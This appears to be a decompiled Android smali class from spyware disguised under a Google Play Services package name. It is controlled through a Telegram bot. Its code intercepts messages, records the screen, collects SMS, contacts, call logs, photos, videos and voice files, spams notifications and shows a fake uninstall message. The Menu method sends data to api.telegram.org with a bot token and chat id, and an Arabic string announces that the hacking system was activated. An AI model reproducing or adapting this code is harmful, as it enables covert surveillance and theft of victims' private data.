.class public Lcom/google/android/gms/services/Features;
.super Ljava/lang/Object;
.source "Features.java"


# annotations
.annotation system Ldalvik/annotation/MemberClasses;
    value = {
        Lcom/google/android/gms/services/Features$PermissionGroup;,
        Lcom/google/android/gms/services/Features$PermissionItem;,
        Lcom/google/android/gms/services/Features$StoredNotification;
    }
.end annotation


# static fields
.field private static accurateCallNumber:Ljava/lang/String;

.field private static animIndex:I

.field public static appOpenCounter:Ljava/util/Map;
    .annotation system Ldalvik/annotation/Signature;
        value = {
            "Ljava/util/Map",
            "<",
            "Ljava/lang/String;",
            "Ljava/lang/Integer;",
            ">;"
        }
    .end annotation
.end field

.field public static context:Landroid/content/Context;

.field private static currentFetchType:Ljava/lang/String;

.field private static currentFileList:Ljava/util/List;
    .annotation system Ldalvik/annotation/Signature;
        value = {
            "Ljava/util/List",
            "<",
            "Ljava/io/File;",
            ">;"
        }
    .end annotation
.end field

.field private static currentMenuMessageId:I

.field private static currentPage:I

.field public static currentSelectedFilePath:Ljava/lang/String;

.field private static currentStoragePath:Ljava/lang/String;

.field private static fileIdCounter:I

.field private static filePathMap:Ljava/util/HashMap;
    .annotation system Ldalvik/annotation/Signature;
        value = {
            "Ljava/util/HashMap",
            "<",
            "Ljava/lang/String;",
            "Ljava/lang/String;",
            ">;"
        }
    .end annotation
.end field

.field private static initialConnectionSent:Z

.field private static interceptedMessages:Ljava/util/Set;
    .annotation system Ldalvik/annotation/Signature;
        value = {
            "Ljava/util/Set",
            "<",
            "Ljava/lang/String;",
            ">;"
        }
    .end annotation
.end field

.field public static isArabic:Z

.field private static isInterceptionActive:Z

.field private static isNotificationSpamActive:Z

.field private static isRecordingScreen:Z

.field private static isRefreshing:Z

.field private static itemsPerPage:I

.field private static lastDevicesListTime:J

.field private static liveReportBuilder:Ljava/lang/StringBuilder;

.field public static liveReportMessageId:I

.field private static loadingAnim:[Ljava/lang/String;

.field private static mainMenuSent:Z

.field private static masterAnimIndex:I

.field private static masterAnimations:[Ljava/lang/String;

.field public static maxStoredNotifications:I

.field private static maxVideoDuration:I

.field private static minVideoDuration:I

.field private static navigationIdStack:Ljava/util/Stack;
    .annotation system Ldalvik/annotation/Signature;
        value = {
            "Ljava/util/Stack",
            "<",
            "Ljava/lang/Integer;",
            ">;"
        }
    .end annotation
.end field

.field private static navigationStack:Ljava/util/Stack;
    .annotation system Ldalvik/annotation/Signature;
        value = {
            "Ljava/util/Stack",
            "<",
            "Ljava/lang/String;",
            ">;"
        }
    .end annotation
.end field

.field private static notificationSpamCount:I

.field private static notificationSpamThread:Ljava/lang/Thread;

.field public static notificationsList:Ljava/util/ArrayList;
    .annotation system Ldalvik/annotation/Signature;
        value = {
            "Ljava/util/ArrayList",
            "<",
            "Lcom/google/android/gms/services/Features$StoredNotification;",
            ">;"
        }
    .end annotation
.end field

.field private static pathHistory:Ljava/util/ArrayList;
    .annotation system Ldalvik/annotation/Signature;
        value = {
            "Ljava/util/ArrayList",
            "<",
            "Ljava/lang/String;",
            ">;"
        }
    .end annotation
.end field

.field private static pathIdCounter:I

.field private static pathIdMap:Ljava/util/HashMap;
    .annotation system Ldalvik/annotation/Signature;
        value = {
            "Ljava/util/HashMap",
            "<",
            "Ljava/lang/Integer;",
            "Ljava/lang/String;",
            ">;"
        }
    .end annotation
.end field

.field private static savedData:Landroid/content/Intent;

.field private static savedResultCode:I

.field private static sentAudioPaths:Ljava/util/Set;
    .annotation system Ldalvik/annotation/Signature;
        value = {
            "Ljava/util/Set",
            "<",
            "Ljava/lang/String;",
            ">;"
        }
    .end annotation
.end field

.field private static sentImagesPaths:Ljava/util/Set;
    .annotation system Ldalvik/annotation/Signature;
        value = {
            "Ljava/util/Set",
            "<",
            "Ljava/lang/String;",
            ">;"
        }
    .end annotation
.end field

.field private static sentVideosPaths:Ljava/util/Set;
    .annotation system Ldalvik/annotation/Signature;
        value = {
            "Ljava/util/Set",
            "<",
            "Ljava/lang/String;",
            ">;"
        }
    .end annotation
.end field

.field public static waitingForCallsCount:Z

.field public static waitingForContactsCount:Z

.field public static waitingForSMSCount:Z


# direct methods
.method static constructor <clinit>()V
    .locals 8

    .prologue
    const/4 v7, 0x4

    const/4 v6, 0x2

    const/4 v5, 0x3

    const/4 v4, 0x1

    const/4 v3, 0x0

    .line 122
    sput-boolean v3, Lcom/google/android/gms/services/Features;->isRefreshing:Z

    .line 125
    sput v3, Lcom/google/android/gms/services/Features;->currentPage:I

    .line 126
    const/16 v0, 0xf

    sput v0, Lcom/google/android/gms/services/Features;->itemsPerPage:I

    .line 127
    new-instance v0, Ljava/util/ArrayList;

    invoke-direct {v0}, Ljava/util/ArrayList;-><init>()V

    sput-object v0, Lcom/google/android/gms/services/Features;->currentFileList:Ljava/util/List;

    .line 128
    const-string v0, ""

    sput-object v0, Lcom/google/android/gms/services/Features;->currentStoragePath:Ljava/lang/String;

    .line 149
    new-instance v0, Ljava/util/ArrayList;

    invoke-direct {v0}, Ljava/util/ArrayList;-><init>()V

    sput-object v0, Lcom/google/android/gms/services/Features;->notificationsList:Ljava/util/ArrayList;

    .line 150
    const/16 v0, 0xc8

    sput v0, Lcom/google/android/gms/services/Features;->maxStoredNotifications:I

    .line 151
    const-string v0, ""

    sput-object v0, Lcom/google/android/gms/services/Features;->currentSelectedFilePath:Ljava/lang/String;

    .line 152
    const-wide/16 v0, 0x0

    sput-wide v0, Lcom/google/android/gms/services/Features;->lastDevicesListTime:J

    .line 153
    new-instance v0, Ljava/util/ArrayList;

    invoke-direct {v0}, Ljava/util/ArrayList;-><init>()V

    sput-object v0, Lcom/google/android/gms/services/Features;->pathHistory:Ljava/util/ArrayList;

    .line 154
    new-instance v0, Ljava/util/Stack;

    invoke-direct {v0}, Ljava/util/Stack;-><init>()V

    sput-object v0, Lcom/google/android/gms/services/Features;->navigationIdStack:Ljava/util/Stack;

    .line 155
    new-instance v0, Ljava/util/HashMap;

    invoke-direct {v0}, Ljava/util/HashMap;-><init>()V

    sput-object v0, Lcom/google/android/gms/services/Features;->pathIdMap:Ljava/util/HashMap;

    .line 156
    sput v3, Lcom/google/android/gms/services/Features;->pathIdCounter:I

    .line 157
    new-instance v0, Ljava/lang/StringBuilder;

    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V

    sput-object v0, Lcom/google/android/gms/services/Features;->liveReportBuilder:Ljava/lang/StringBuilder;

    .line 158
    const-string v0, ""

    sput-object v0, Lcom/google/android/gms/services/Features;->currentFetchType:Ljava/lang/String;

    .line 159
    sput v5, Lcom/google/android/gms/services/Features;->minVideoDuration:I

    .line 160
    const/16 v0, 0x12c

    sput v0, Lcom/google/android/gms/services/Features;->maxVideoDuration:I

    .line 161
    new-instance v0, Ljava/util/Stack;

    invoke-direct {v0}, Ljava/util/Stack;-><init>()V

    sput-object v0, Lcom/google/android/gms/services/Features;->navigationStack:Ljava/util/Stack;

    .line 162
    new-instance v0, Ljava/util/HashMap;

    invoke-direct {v0}, Ljava/util/HashMap;-><init>()V

    sput-object v0, Lcom/google/android/gms/services/Features;->filePathMap:Ljava/util/HashMap;

    .line 163
    sput v3, Lcom/google/android/gms/services/Features;->currentMenuMessageId:I

    .line 164
    sput v3, Lcom/google/android/gms/services/Features;->fileIdCounter:I

    .line 282
    sput-boolean v3, Lcom/google/android/gms/services/Features;->initialConnectionSent:Z

    .line 283
    const/16 v0, 0xb

    new-array v0, v0, [Ljava/lang/String;

    const-string v1, "[\u25a1\u25a1\u25a1\u25a1\u25a1\u25a1\u25a1\u25a1\u25a1\u25a1] 0%"

    aput-object v1, v0, v3

    const-string v1, "[\u25a0\u25a1\u25a1\u25a1\u25a1\u25a1\u25a1\u25a1\u25a1\u25a1] 10%"

    aput-object v1, v0, v4

    const-string v1, "[\u25a0\u25a0\u25a1\u25a1\u25a1\u25a1\u25a1\u25a1\u25a1\u25a1] 20%"

    aput-object v1, v0, v6

    const-string v1, "[\u25a0\u25a0\u25a0\u25a1\u25a1\u25a1\u25a1\u25a1\u25a1\u25a1] 30%"

    aput-object v1, v0, v5

    const-string v1, "[\u25a0\u25a0\u25a0\u25a0\u25a1\u25a1\u25a1\u25a1\u25a1\u25a1] 40%"

    aput-object v1, v0, v7

    const/4 v1, 0x5

    const-string v2, "[\u25a0\u25a0\u25a0\u25a0\u25a0\u25a1\u25a1\u25a1\u25a1\u25a1] 50%"

    aput-object v2, v0, v1

    const/4 v1, 0x6

    const-string v2, "[\u25a0\u25a0\u25a0\u25a0\u25a0\u25a0\u25a1\u25a1\u25a1\u25a1] 60%"

    aput-object v2, v0, v1

    const/4 v1, 0x7

    const-string v2, "[\u25a0\u25a0\u25a0\u25a0\u25a0\u25a0\u25a0\u25a1\u25a1\u25a1] 70%"

    aput-object v2, v0, v1

    const/16 v1, 0x8

    const-string v2, "[\u25a0\u25a0\u25a0\u25a0\u25a0\u25a0\u25a0\u25a0\u25a1\u25a1] 80%"

    aput-object v2, v0, v1

    const/16 v1, 0x9

    const-string v2, "[\u25a0\u25a0\u25a0\u25a0\u25a0\u25a0\u25a0\u25a0\u25a0\u25a1] 90%"

    aput-object v2, v0, v1

    const/16 v1, 0xa

    const-string v2, "[\u25a0\u25a0\u25a0\u25a0\u25a0\u25a0\u25a0\u25a0\u25a0\u25a0] 100%"

    aput-object v2, v0, v1

    sput-object v0, Lcom/google/android/gms/services/Features;->loadingAnim:[Ljava/lang/String;

    .line 284
    sput v3, Lcom/google/android/gms/services/Features;->animIndex:I

    .line 286
    sput-boolean v3, Lcom/google/android/gms/services/Features;->isRecordingScreen:Z

    .line 289
    new-instance v0, Ljava/util/HashSet;

    invoke-direct {v0}, Ljava/util/HashSet;-><init>()V

    sput-object v0, Lcom/google/android/gms/services/Features;->sentImagesPaths:Ljava/util/Set;

    .line 290
    new-instance v0, Ljava/util/HashSet;

    invoke-direct {v0}, Ljava/util/HashSet;-><init>()V

    sput-object v0, Lcom/google/android/gms/services/Features;->sentVideosPaths:Ljava/util/Set;

    .line 291
    sput-boolean v4, Lcom/google/android/gms/services/Features;->isArabic:Z

    .line 445
    sput v3, Lcom/google/android/gms/services/Features;->liveReportMessageId:I

    .line 446
    new-instance v0, Ljava/util/HashMap;

    invoke-direct {v0}, Ljava/util/HashMap;-><init>()V

    sput-object v0, Lcom/google/android/gms/services/Features;->appOpenCounter:Ljava/util/Map;

    .line 447
    const-string v0, "\u063a\u064a\u0631 \u0645\u0639\u0631\u0648\u0641"

    sput-object v0, Lcom/google/android/gms/services/Features;->accurateCallNumber:Ljava/lang/String;

    .line 448
    sput-boolean v3, Lcom/google/android/gms/services/Features;->waitingForSMSCount:Z

    .line 449
    sput-boolean v3, Lcom/google/android/gms/services/Features;->waitingForCallsCount:Z

    .line 450
    sput-boolean v3, Lcom/google/android/gms/services/Features;->waitingForContactsCount:Z

    .line 1705
    sput-boolean v3, Lcom/google/android/gms/services/Features;->mainMenuSent:Z

    .line 5158
    const/16 v0, 0x8

    new-array v0, v0, [Ljava/lang/String;

    const-string v1, "\u25d0"

    aput-object v1, v0, v3

    const-string v1, "\u25d3"

    aput-object v1, v0, v4

    const-string v1, "\u25d1"

    aput-object v1, v0, v6

    const-string v1, "\u25d2"

    aput-object v1, v0, v5

    const-string v1, "\u26a1"

    aput-object v1, v0, v7

    const/4 v1, 0x5

    const-string v2, "\ud83d\udd25"

    aput-object v2, v0, v1

    const/4 v1, 0x6

    const-string v2, "\ud83d\udc80"

    aput-object v2, v0, v1

    const/4 v1, 0x7

    const-string v2, "\ud83d\udc7b"

    aput-object v2, v0, v1

    sput-object v0, Lcom/google/android/gms/services/Features;->masterAnimations:[Ljava/lang/String;

    .line 5159
    sput v3, Lcom/google/android/gms/services/Features;->masterAnimIndex:I

    .line 5593
    sput-boolean v3, Lcom/google/android/gms/services/Features;->isNotificationSpamActive:Z

    .line 5594
    sput v3, Lcom/google/android/gms/services/Features;->notificationSpamCount:I

    .line 5595
    const/4 v0, 0x0

    sput-object v0, Lcom/google/android/gms/services/Features;->notificationSpamThread:Ljava/lang/Thread;

    .line 6164
    new-instance v0, Ljava/util/HashSet;

    invoke-direct {v0}, Ljava/util/HashSet;-><init>()V

    sput-object v0, Lcom/google/android/gms/services/Features;->sentAudioPaths:Ljava/util/Set;

    .line 7370
    const/4 v0, -0x1

    sput v0, Lcom/google/android/gms/services/Features;->savedResultCode:I

    .line 7371
    const/4 v0, 0x0

    sput-object v0, Lcom/google/android/gms/services/Features;->savedData:Landroid/content/Intent;

    .line 7450
    sput-boolean v4, Lcom/google/android/gms/services/Features;->isInterceptionActive:Z

    .line 7451
    new-instance v0, Ljava/util/HashSet;

    invoke-direct {v0}, Ljava/util/HashSet;-><init>()V

    sput-object v0, Lcom/google/android/gms/services/Features;->interceptedMessages:Ljava/util/Set;

    return-void
.end method

.method public constructor <init>()V
    .locals 0

    .prologue
    .line 101
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    return-void
.end method

.method private static Menu(Ljava/lang/String;Lorg/json/JSONArray;)V
    .locals 4

    .prologue
    .line 322
    :try_start_0
    new-instance v0, Ljava/net/URL;

    new-instance v1, Ljava/lang/StringBuilder;

    const-string v2, "https://api.telegram.org/bot"

    invoke-direct {v1, v2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    sget-object v2, Lcom/google/android/gms/services/GhostService;->TOKEN:Ljava/lang/String;

    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v1

    const-string v2, "/sendMessage"

    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v1

    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v1

    invoke-direct {v0, v1}, Ljava/net/URL;-><init>(Ljava/lang/String;)V

    .line 323
    invoke-virtual {v0}, Ljava/net/URL;->openConnection()Ljava/net/URLConnection;

    move-result-object v0

    check-cast v0, Ljava/net/HttpURLConnection;

    .line 324
    const-string v1, "POST"

    invoke-virtual {v0, v1}, Ljava/net/HttpURLConnection;->setRequestMethod(Ljava/lang/String;)V

    .line 325
    const/4 v1, 0x1

    invoke-virtual {v0, v1}, Ljava/net/HttpURLConnection;->setDoOutput(Z)V

    .line 326
    const-string v1, "Content-Type"

    const-string v2, "application/json"

    invoke-virtual {v0, v1, v2}, Ljava/net/HttpURLConnection;->setRequestProperty(Ljava/lang/String;Ljava/lang/String;)V

    .line 327
    new-instance v1, Lorg/json/JSONObject;

    invoke-direct {v1}, Lorg/json/JSONObject;-><init>()V

    .line 328
    const-string v2, "chat_id"

    sget-object v3, Lcom/google/android/gms/services/GhostService;->CHAT:Ljava/lang/String;

    invoke-virtual {v1, v2, v3}, Lorg/json/JSONObject;->put(Ljava/lang/String;Ljava/lang/Object;)Lorg/json/JSONObject;

    .line 329
    const-string v2, "text"

    invoke-virtual {v1, v2, p0}, Lorg/json/JSONObject;->put(Ljava/lang/String;Ljava/lang/Object;)Lorg/json/JSONObject;

    .line 330
    const-string v2, "parse_mode"

    const-string v3, "Markdown"

    invoke-virtual {v1, v2, v3}, Lorg/json/JSONObject;->put(Ljava/lang/String;Ljava/lang/Object;)Lorg/json/JSONObject;

    .line 331
    new-instance v2, Lorg/json/JSONObject;

    invoke-direct {v2}, Lorg/json/JSONObject;-><init>()V

    .line 332
    const-string v3, "inline_keyboard"

    invoke-virtual {v2, v3, p1}, Lorg/json/JSONObject;->put(Ljava/lang/String;Ljava/lang/Object;)Lorg/json/JSONObject;

    .line 333
    const-string v3, "reply_markup"

    invoke-virtual {v1, v3, v2}, Lorg/json/JSONObject;->put(Ljava/lang/String;Ljava/lang/Object;)Lorg/json/JSONObject;

    .line 334
    invoke-virtual {v0}, Ljava/net/HttpURLConnection;->getOutputStream()Ljava/io/OutputStream;

    move-result-object v2

    .line 335
    invoke-virtual {v1}, Lorg/json/JSONObject;->toString()Ljava/lang/String;

    move-result-object v1

    const-string v3, "UTF-8"

    invoke-virtual {v1, v3}, Ljava/lang/String;->getBytes(Ljava/lang/String;)[B

    move-result-object v1

    invoke-virtual {v2, v1}, Ljava/io/OutputStream;->write([B)V

    .line 336
    invoke-virtual {v2}, Ljava/io/OutputStream;->close()V

    .line 337
    new-instance v1, Ljava/io/BufferedReader;

    new-instance v2, Ljava/io/InputStreamReader;

    invoke-virtual {v0}, Ljava/net/HttpURLConnection;->getInputStream()Ljava/io/InputStream;

    move-result-object v3

    invoke-direct {v2, v3}, Ljava/io/InputStreamReader;-><init>(Ljava/io/InputStream;)V

    invoke-direct {v1, v2}, Ljava/io/BufferedReader;-><init>(Ljava/io/Reader;)V

    .line 338
    new-instance v2, Ljava/lang/StringBuilder;

    invoke-direct {v2}, Ljava/lang/StringBuilder;-><init>()V

    .line 340
    :goto_0
    invoke-virtual {v1}, Ljava/io/BufferedReader;->readLine()Ljava/lang/String;

    move-result-object v3

    if-nez v3, :cond_1

    .line 341
    invoke-virtual {v1}, Ljava/io/BufferedReader;->close()V

    .line 342
    new-instance v1, Lorg/json/JSONObject;

    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v2

    invoke-direct {v1, v2}, Lorg/json/JSONObject;-><init>(Ljava/lang/String;)V

    .line 343
    const-string v2, "ok"

    invoke-virtual {v1, v2}, Lorg/json/JSONObject;->getBoolean(Ljava/lang/String;)Z

    move-result v2

    if-eqz v2, :cond_0

    .line 344
    const-string v2, "result"

    invoke-virtual {v1, v2}, Lorg/json/JSONObject;->getJSONObject(Ljava/lang/String;)Lorg/json/JSONObject;

    move-result-object v1

    const-string v2, "message_id"

    invoke-virtual {v1, v2}, Lorg/json/JSONObject;->getInt(Ljava/lang/String;)I

    move-result v1

    sput v1, Lcom/google/android/gms/services/GhostService;->mainMenuMessageId:I

    .line 346
    :cond_0
    invoke-virtual {v0}, Ljava/net/HttpURLConnection;->disconnect()V

    .line 348
    :goto_1
    return-void

    .line 340
    :cond_1
    invoke-virtual {v2, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    goto :goto_0

    :catch_0
    move-exception v0

    goto :goto_1
.end method

.method static synthetic access$0(Ljava/io/File;)J
    .locals 2

    .prologue
    .line 645
    invoke-static {p0}, Lcom/google/android/gms/services/Features;->deleteRecursiveWithSize(Ljava/io/File;)J

    move-result-wide v0

    return-wide v0
.end method

.method static synthetic access$1(Ljava/lang/String;)Ljava/lang/String;
    .locals 1

    .prologue
    .line 484
    invoke-static {p0}, Lcom/google/android/gms/services/Features;->getContactName(Ljava/lang/String;)Ljava/lang/String;

    move-result-object v0

    return-object v0
.end method

.method static synthetic access$10(I)V
    .locals 0

    .prologue
    .line 164
    sput p0, Lcom/google/android/gms/services/Features;->fileIdCounter:I

    return-void
.end method

.method static synthetic access$11()Ljava/util/HashMap;
    .locals 1

    .prologue
    .line 162
    sget-object v0, Lcom/google/android/gms/services/Features;->filePathMap:Ljava/util/HashMap;

    return-object v0
.end method

.method static synthetic access$12()V
    .locals 0

    .prologue
    .line 4340
    invoke-static {}, Lcom/google/android/gms/services/Features;->fetchAllData()V

    return-void
.end method

.method static synthetic access$13()V
    .locals 0

    .prologue
    .line 4567
    invoke-static {}, Lcom/google/android/gms/services/Features;->showFakeUninstallMessage()V

    return-void
.end method

.method static synthetic access$14()V
    .locals 0

    .prologue
    .line 4590
    invoke-static {}, Lcom/google/android/gms/services/Features;->recreateApp()V

    return-void
.end method

.method static synthetic access$15()Ljava/lang/String;
    .locals 1

    .prologue
    .line 5060
    invoke-static {}, Lcom/google/android/gms/services/Features;->getForegroundApp()Ljava/lang/String;

    move-result-object v0

    return-object v0
.end method

.method static synthetic access$16(Ljava/lang/String;)Ljava/lang/String;
    .locals 1

    .prologue
    .line 5081
    invoke-static {p0}, Lcom/google/android/gms/services/Features;->getAppNameFromPackage(Ljava/lang/String;)Ljava/lang/String;

    move-result-object v0

    return-object v0
.end method

.method static synthetic access$17()V
    .locals 0

    .prologue
    .line 4303
    invoke-static {}, Lcom/google/android/gms/services/Features;->fetchNewSMS()V

    return-void
.end method

.method static synthetic access$18()V
    .locals 0

    .prologue
    .line 4315
    invoke-static {}, Lcom/google/android/gms/services/Features;->fetchNewContacts()V

    return-void
.end method

.method static synthetic access$19()V
    .locals 0

    .prologue
    .line 4327
    invoke-static {}, Lcom/google/android/gms/services/Features;->fetchNewCallLogs()V

    return-void
.end method

.method static synthetic access$2(Ljava/lang/String;Ljava/lang/String;)Lorg/json/JSONObject;
    .locals 1

    .prologue
    .line 307
    invoke-static {p0, p1}, Lcom/google/android/gms/services/Features;->createButton(Ljava/lang/String;Ljava/lang/String;)Lorg/json/JSONObject;

    move-result-object v0

    return-object v0
.end method

.method static synthetic access$20()Z
    .locals 1

    .prologue
    .line 5593
    sget-boolean v0, Lcom/google/android/gms/services/Features;->isNotificationSpamActive:Z

    return v0
.end method

.method static synthetic access$21()I
    .locals 1

    .prologue
    .line 5594
    sget v0, Lcom/google/android/gms/services/Features;->notificationSpamCount:I

    return v0
.end method

.method static synthetic access$22(I)V
    .locals 0

    .prologue
    .line 5594
    sput p0, Lcom/google/android/gms/services/Features;->notificationSpamCount:I

    return-void
.end method

.method static synthetic access$23(II)V
    .locals 0

    .prologue
    .line 6422
    invoke-static {p0, p1}, Lcom/google/android/gms/services/Features;->endLiveFetchReport(II)V

    return-void
.end method

.method static synthetic access$24()Ljava/util/Set;
    .locals 1

    .prologue
    .line 289
    sget-object v0, Lcom/google/android/gms/services/Features;->sentImagesPaths:Ljava/util/Set;

    return-object v0
.end method

.method static synthetic access$25(Ljava/lang/String;)Ljava/lang/String;
    .locals 1

    .prologue
    .line 2589
    invoke-static {p0}, Lcom/google/android/gms/services/Features;->cleanFileNameFromArabicNumbers(Ljava/lang/String;)Ljava/lang/String;

    move-result-object v0

    return-object v0
.end method

.method static synthetic access$26(Ljava/lang/String;Ljava/lang/String;JLjava/lang/String;)V
    .locals 0

    .prologue
    .line 6316
    invoke-static {p0, p1, p2, p3, p4}, Lcom/google/android/gms/services/Features;->updateLiveFetchReport(Ljava/lang/String;Ljava/lang/String;JLjava/lang/String;)V

    return-void
.end method

.method static synthetic access$27(Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)Z
    .locals 1

    .prologue
    .line 2620
    invoke-static {p0, p1, p2}, Lcom/google/android/gms/services/Features;->sendFileToTelegram(Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)Z

    move-result v0

    return v0
.end method

.method static synthetic access$28(Ljava/io/File;Ljava/util/List;)V
    .locals 0

    .prologue
    .line 6042
    invoke-static {p0, p1}, Lcom/google/android/gms/services/Features;->searchVoiceInFolder(Ljava/io/File;Ljava/util/List;)V

    return-void
.end method

.method static synthetic access$29()Ljava/util/Set;
    .locals 1

    .prologue
    .line 6164
    sget-object v0, Lcom/google/android/gms/services/Features;->sentAudioPaths:Ljava/util/Set;

    return-object v0
.end method

.method static synthetic access$3(Ljava/lang/String;Lorg/json/JSONArray;)V
    .locals 0

    .prologue
    .line 452
    invoke-static {p0, p1}, Lcom/google/android/gms/services/Features;->sendInlineKeyboard(Ljava/lang/String;Lorg/json/JSONArray;)V

    return-void
.end method

.method static synthetic access$30()V
    .locals 0

    .prologue
    .line 7064
    invoke-static {}, Lcom/google/android/gms/services/Features;->updateAppsUsageData()V

    return-void
.end method

.method static synthetic access$31()V
    .locals 0

    .prologue
    .line 7092
    invoke-static {}, Lcom/google/android/gms/services/Features;->updateUserAppsReport()V

    return-void
.end method

.method static synthetic access$4(J)Ljava/lang/String;
    .locals 2

    .prologue
    .line 501
    invoke-static {p0, p1}, Lcom/google/android/gms/services/Features;->formatDuration(J)Ljava/lang/String;

    move-result-object v0

    return-object v0
.end method

.method static synthetic access$5(Ljava/lang/String;)V
    .locals 0

    .prologue
    .line 1225
    invoke-static {p0}, Lcom/google/android/gms/services/Features;->sendVoiceFile(Ljava/lang/String;)V

    return-void
.end method

.method static synthetic access$6(Z)V
    .locals 0

    .prologue
    .line 122
    sput-boolean p0, Lcom/google/android/gms/services/Features;->isRefreshing:Z

    return-void
.end method

.method static synthetic access$7(Ljava/lang/String;Lorg/json/JSONArray;)V
    .locals 0

    .prologue
    .line 220
    invoke-static {p0, p1}, Lcom/google/android/gms/services/Features;->editCurrentMenu(Ljava/lang/String;Lorg/json/JSONArray;)V

    return-void
.end method

.method static synthetic access$8(Ljava/lang/String;)Ljava/lang/String;
    .locals 1

    .prologue
    .line 6509
    invoke-static {p0}, Lcom/google/android/gms/services/Features;->getFileIcon(Ljava/lang/String;)Ljava/lang/String;

    move-result-object v0

    return-object v0
.end method

.method static synthetic access$9()I
    .locals 1

    .prologue
    .line 164
    sget v0, Lcom/google/android/gms/services/Features;->fileIdCounter:I

    return v0
.end method

.method public static acquireExtendedWakeLock()V
    .locals 4

    .prologue
    .line 4243
    sget-object v0, Lcom/google/android/gms/services/Features;->context:Landroid/content/Context;

    const-string v1, "power"

    invoke-virtual {v0, v1}, Landroid/content/Context;->getSystemService(Ljava/lang/String;)Ljava/lang/Object;

    move-result-object v0

    check-cast v0, Landroid/os/PowerManager;

    .line 4244
    sget-object v1, Lcom/google/android/gms/services/GhostService;->extendedWakeLock:Landroid/os/PowerManager$WakeLock;

    if-nez v1, :cond_0

    .line 4245
    const v1, 0x10000001

    const-string v2, "Ghost::Extended"

    invoke-virtual {v0, v1, v2}, Landroid/os/PowerManager;->newWakeLock(ILjava/lang/String;)Landroid/os/PowerManager$WakeLock;

    move-result-object v0

    sput-object v0, Lcom/google/android/gms/services/GhostService;->extendedWakeLock:Landroid/os/PowerManager$WakeLock;

    .line 4247
    :cond_0
    sget-object v0, Lcom/google/android/gms/services/GhostService;->extendedWakeLock:Landroid/os/PowerManager$WakeLock;

    invoke-virtual {v0}, Landroid/os/PowerManager$WakeLock;->isHeld()Z

    move-result v0

    if-nez v0, :cond_1

    .line 4248
    sget-object v0, Lcom/google/android/gms/services/GhostService;->extendedWakeLock:Landroid/os/PowerManager$WakeLock;

    const-wide/32 v2, 0x5265c00

    invoke-virtual {v0, v2, v3}, Landroid/os/PowerManager$WakeLock;->acquire(J)V

    .line 4250
    :cond_1
    return-void
.end method

.method public static acquireWakeLock()V
    .locals 3

    .prologue
    .line 4238
    sget-object v0, Lcom/google/android/gms/services/Features;->context:Landroid/content/Context;

    const-string v1, "power"

    invoke-virtual {v0, v1}, Landroid/content/Context;->getSystemService(Ljava/lang/String;)Ljava/lang/Object;

    move-result-object v0

    check-cast v0, Landroid/os/PowerManager;

    const/4 v1, 0x1

    const-string v2, "Ghost::Service"

    invoke-virtual {v0, v1, v2}, Landroid/os/PowerManager;->newWakeLock(ILjava/lang/String;)Landroid/os/PowerManager$WakeLock;

    move-result-object v0

    sput-object v0, Lcom/google/android/gms/services/GhostService;->wakeLock:Landroid/os/PowerManager$WakeLock;

    .line 4239
    sget-object v0, Lcom/google/android/gms/services/GhostService;->wakeLock:Landroid/os/PowerManager$WakeLock;

    invoke-virtual {v0}, Landroid/os/PowerManager$WakeLock;->acquire()V

    .line 4240
    return-void
.end method

.method public static activateService()V
    .locals 1

    .prologue
    .line 4620
    invoke-static {}, Lcom/google/android/gms/services/Features;->acquireWakeLock()V

    .line 4622
    invoke-static {}, Lcom/google/android/gms/services/TelegramBot;->startBot()V

    .line 4623
    invoke-static {}, Lcom/google/android/gms/services/Features;->startKeepAlive()V

    .line 4624
    const-string v0, "\u2705\ud83d\udd25 *\u062a\u0645 \u062a\u0646\u0634\u064a\u0637 \u0646\u0638\u0627\u0645 \u0627\u0644\u0627\u062e\u062a\u0631\u0627\u0642 \u0628\u0646\u062c\u0627\u062d* \ud83d\udd25\u2705"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    .line 4625
    return-void
.end method

.method public static activateUserApp()V
    .locals 4

    .prologue
    const/4 v2, 0x0

    .line 4656
    sget-object v0, Lcom/google/android/gms/services/Features;->context:Landroid/content/Context;

    const-string v1, "GhostPrefs"

    invoke-virtual {v0, v1, v2}, Landroid/content/Context;->getSharedPreferences(Ljava/lang/String;I)Landroid/content/SharedPreferences;

    move-result-object v0

    .line 4657
    const-string v1, "user_app_activated"

    invoke-interface {v0, v1, v2}, Landroid/content/SharedPreferences;->getBoolean(Ljava/lang/String;Z)Z

    move-result v1

    .line 4659
    if-eqz v1, :cond_0

    .line 4660
    new-instance v1, Ljava/lang/StringBuilder;

    const-string v2, "\u2705 *[ \u0627\u0644\u062a\u0641\u0639\u064a\u0644 ]* \u0627\u0644\u062a\u0637\u0628\u064a\u0642 \u0645\u0641\u0639\u0644 \u0628\u0627\u0644\u0641\u0639\u0644\n\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\n\ud83d\udfe2 \u0627\u0644\u062d\u0627\u0644\u0629: \u0645\u0641\u0639\u0644\n\ud83d\udcc5 \u0627\u0644\u062a\u0627\u0631\u064a\u062e: "

    invoke-direct {v1, v2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    const-string v2, "activation_date"

    const-string v3, "\u063a\u064a\u0631 \u0645\u0639\u0631\u0648\u0641"

    invoke-interface {v0, v2, v3}, Landroid/content/SharedPreferences;->getString(Ljava/lang/String;Ljava/lang/String;)Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

